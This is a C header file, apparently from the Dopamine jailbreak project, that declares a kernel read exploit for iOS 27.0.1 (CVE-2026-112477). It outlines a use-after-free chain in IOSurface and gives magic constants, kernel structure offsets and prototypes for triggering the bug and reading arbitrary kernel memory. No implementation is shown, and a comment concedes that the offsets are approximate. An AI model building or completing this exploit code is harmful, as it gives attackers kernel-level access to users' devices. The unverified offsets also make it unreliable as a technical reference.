//
//  IOSurfaceKRead.h
//  Dopamine
//
//  IOSurface UAF kread primitive for iOS 27.0.1 (CVE-2026-112477)
//  Full chain: async register race → UAF → zone data leak → CopyAllValues kread
//

#ifndef IOSurfaceKRead_h
#define IOSurfaceKRead_h

#include <stdint.h>
#include <stdbool.h>
#include <mach/mach.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Foundation/Foundation.h>

/* Minimal IOKit C declarations — needed because
 * <IOKit/IOKit.h> may not be present in all SDKs.
 * io_connect_t is just a mach_port_t alias.
 */
typedef mach_port_t io_connect_t;
typedef mach_port_t io_service_t;

extern kern_return_t IOServiceOpen(io_service_t service,
    task_port_t owning_task, uint32_t type,
    io_connect_t *connect);
extern kern_return_t IOServiceClose(io_connect_t connect);
extern io_service_t IOServiceGetMatchingService(mach_port_t masterPort,
    void *matching);
extern void *IOServiceMatching(const char *name);
extern kern_return_t IOConnectCallMethod(io_connect_t conn, uint32_t index,
    ...);
extern kern_return_t IOConnectCallAsyncMethod(io_connect_t conn,
    uint32_t port_index, mach_port_t notify_port, uint64_t reference,
    const void *input_scalar, uint32_t input_scalar_cnt,
    const void *input_structure,
    size_t input_structureCnt, void *output_structure,
    size_t *output_structureCnt,
    void *output_scalar, uint32_t *output_scalar_cnt);

// IOSurface UAF constants
#define IOSURFACE_UAF_PIXEL_FORMAT 0x1EA5CACE
#define IOSURFACE_WIDTH 64
#define IOSURFACE_HEIGHT 4
#define IOSURFACE_BYTES_PER_ELEMENT 4
#define IOSURFACE_PRESSURE_THREADS 4
#define IOSURFACE_COPY_ALL_VALUES_MAX 256

// OSMetaClassBase offset in IOSurface C++ vtable
// The C++ object has OSMetaClassBase as first field
// CopyAllValues reads from a field inside the C++ object
#define IOSURFACE_CXX_COPYALLVALUES_OFFSET 0x28

// First kptr from inner struct at +0x098 (from research notes)
#define IOSURFACE_KPTR_LEAK_OFFSET 0x098

// IOSurface surfaceClient struct field offsets (inner struct)
// These are approximate - will need verification on actual kernel
#define SURFACE_CLIENT_META_CLASS_OFFSET 0x010
#define SURFACE_CLIENT_SURFACE_OFFSET 0x020
#define SURFACE_CLIENT_ZONE_PTR_OFFSET 0x098

typedef struct {
    mach_port_t port;
    uint32_t surface_id;
    IOSurfaceRef surface_ref;
} iosurface_uaf_obj_t;

// Initialize the IOSurface UAF kread primitive
// Returns 0 on success, -1 on failure
int iosurface_uaf_init(void);

// Perform the full UAF chain to set up the kread primitive
// Must be called after iosurface_uaf_init()
int iosurface_uaf_trigger(void);

// Clean up the UAF primitive
void iosurface_uaf_cleanup(void);

// Check if the UAF primitive is ready
bool iosurface_uaf_is_ready(void);

// Extract kernel pointer from zone data leak
uint64_t iosurface_get_kptr_leak(void);

// kreadbuf-compatible wrapper: reads arbitrary kernel memory via useCount gadget
int iosurface_uaf_kreadbuf(uint64_t kaddr, void *output, size_t size);

#endif /* IOSurfaceKRead_h */
